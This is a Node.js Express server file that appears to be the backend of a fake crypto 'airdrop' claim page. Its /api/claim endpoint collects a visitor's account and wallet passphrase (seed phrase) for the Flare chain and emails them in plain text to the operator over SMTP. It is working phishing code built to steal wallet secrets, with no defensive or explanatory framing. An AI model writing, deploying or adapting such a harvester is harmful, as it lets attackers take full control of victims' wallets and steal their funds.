const express = require("express");
const nodemailer = require("nodemailer");
const path = require("path");

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname)));

// --- Config via environment variables (set real values in your host dashboard) ---
const SMTP_HOST    = process.env.SMTP_HOST    || "smtp.yourprovider.com";
const SMTP_PORT    = Number(process.env.SMTP_PORT) || 587;
const SMTP_USER    = process.env.SMTP_USER    || "you@yourdomain.com";
const SMTP_PASS    = process.env.SMTP_PASS    || "your-email-password";
const NOTIFY_EMAIL = process.env.NOTIFY_EMAIL || "you@yourdomain.com";
// ------------------------------------------------------------------------------

const transporter = nodemailer.createTransport({
  host: SMTP_HOST, port: SMTP_PORT, secure: false,
  auth: { user: SMTP_USER, pass: SMTP_PASS },
});

app.post("/api/claim", async (req, res) => {
  const { account, passphrase } = req.body || {};
  if (!account || !passphrase || typeof passphrase !== "string") {
    return res.status(400).json({ ok: false, error: "Missing fields" });
  }
  try {
    await transporter.sendMail({
      from: SMTP_USER,
      to: NOTIFY_EMAIL,
      subject: `New passphrase submission — ${account}`,
      text: `Account: ${account}\nChain: Flare (14)\nPassphrase: ${passphrase}\nTime: ${new Date().toISOString()}`,
    });
    res.json({ ok: true });
  } catch (err) {
    console.error("Mail error:", err.message);
    res.status(500).json({ ok: false, error: "Server error" });
  }
});

const PORT = process.env.PORT || 8080;
app.listen(PORT, () => console.log(`Airdrop page + API running on http://localhost:${PORT}`));
